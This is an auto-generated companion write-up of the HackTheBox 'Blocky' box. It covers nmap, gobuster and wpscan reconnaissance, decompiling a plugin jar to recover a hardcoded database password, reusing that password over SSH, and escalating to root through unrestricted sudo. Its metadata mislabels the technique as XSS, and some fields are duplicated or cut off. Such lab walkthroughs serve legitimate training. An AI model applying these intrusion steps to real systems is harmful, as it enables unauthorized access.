# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B7F717822FB12F7E`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Blocky/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Blocky/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTFs
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} -o Blocky.nmap ssh is running but that might not be too interesting There's a website running with wordpress on an apache server on port 80 And apparently port 8192 is closed, but accessible? weird

## Concept

nmap -sC -sV {target_ip} -o Blocky.nmap ssh is running but that might not be too interesting There's a website running with wordpress on an apache server on port 80 And apparently port 8192 is closed, but accessible? weird

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- gobuster
- wpscan
- ghidra

## Tools

nmap, gobuster, dirb, nikto, file, ghidra

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -o Blocky.nmap ssh is running but that might not be too interesting There's a website running with wordpress on an apache server on port 80 And apparently port 8192 is closed, but accessible? weird

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2020-11-23 16:26 EST
Nmap scan report for {target_ip}
Host is up (0.049s latency).
Not shown: 996 filtered ports
PORT     STATE  SERVICE VERSION
21/tcp   open   ftp     ProFTPD 1.3.5a
22/tcp   open   ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 d6:2b:99:b4:d5:e7:53:ce:2b:fc:b5:d7:9d:79:fb:a2 (RSA)
|   256 5d:7f:38:95:70:c9:be:ac:67:a0:1e:86:e7:97:84:03 (ECDSA)
|_  256 09:d5:c2:04:95:1a:90:ef:87:56:25:97:df:83:70:67 (ED25519)
80/tcp   open   http    Apache httpd 2.4.18 ((Ubuntu))
|_http-generator: WordPress 4.8
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: BlockyCraft &#8211; Under Construction!
8192/tcp closed sophos
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.49 seconds

### analysis: gobuster

gobuster dir -u http://{target_ip} -w /usr/share/wordlists/dirb/common.txt /wp-admin/ has a login page so does /phpmyadmin/ /plugins/ has some .jar files in it

**Expected:** ===============================================================
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
===============================================================
[+] Url:            http://{target_ip}
[+] Threads:        10
[+] Wordlist:       /usr/share/wordlists/dirb/common.txt
[+] Status codes:   200,204,301,302,307,401,403
[+] User Agent:     gobuster/3.0.1
[+] Timeout:        10s
===============================================================
2020/11/23 16:31:27 Starting gobuster
===============================================================
/.hta (Status: 403)
/.htaccess (Status: 403)
/.htpasswd (Status: 403)
/index.php (Status: 301)
/javascript (Status: 301)
/phpmyadmin (Status: 301)
/plugins (Status: 301)
/server-status (Status: 403)
/wiki (Status: 301)
/wp-admin (Status: 301)
/wp-content (Status: 301)
/wp-includes (Status: 301)
===============================================================
2020/11/23 16:31:53 Finished
===========

### recon: wpscan

wpscan --url {target_ip} --enumerate u Trying several usernames on http://{target_ip}/wp-login.php?action=lostpassword, we can tell that casing doesnt matter

**Expected:** [+] URL: http://{target_ip}/ [{target_ip}]
[+] Started: Mon Nov 23 17:38:07 2020

Interesting Finding(s):

[+] Headers
 | Interesting Entry: Server: Apache/2.4.18 (Ubuntu)
 | Found By: Headers (Passive Detection)
 | Confidence: 100%

[+] XML-RPC seems to be enabled: http://{target_ip}/xmlrpc.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | References:
 |  - http://codex.wordpress.org/XML-RPC_Pingback_API
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_ghost_scanner
 |  - https://www.rapid7.com/db/modules/auxiliary/dos/http/wordpress_xmlrpc_dos
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_xmlrpc_login
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_pingback_access

[+] http://{target_ip}/readme.html
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] Upload directory has listing enabled: http://{target_ip}/wp-content/uploads/
 | Found By: Direct Access (Aggres

### analysis: ghidra

Remember that there were a couple java archives in the plugins folder I dowloaded the one called BlockyCore.jar and disassembled it in ghidra Looking at the main function, we can see the following information:

Documented artifact:
/* Flags:
     ACC_PUBLIC
   
   public BlockyCore()  */

void _void(BlockyCore this)

{
  this.();
  this.sqlHost = "localhost";
  this.sqlUser = "root";
  this.sqlPass = "8YsqfCTnvxAUeduzjNSXe22";
  return;
}

### analysis: ssh

Let's try to ssh into the box with the credentials we got: ssh notch@{target_ip} Type in the password 8YsqfCTnvxAUeduzjNSXe22 Looks like they reused credentials. We can cat user.txt The user flag is <REDACTED_HASH> Note that you could have also done this with ftp and the same credentials Now, we can check sudo priveleges with sudo -l and typing in the same password. We get the following output: Let's run sudo sh and type in the password to get a root shell Now we can cd / and ca

Documented artifact:
Matching Defaults entries for notch on Blocky:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User notch may run the following commands on Blocky:
    (ALL : ALL) ALL

**Expected:** output: Let's run sudo sh and type in the password to get a root shell Now we can cd / and cat root.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Blocky/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Blocky/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
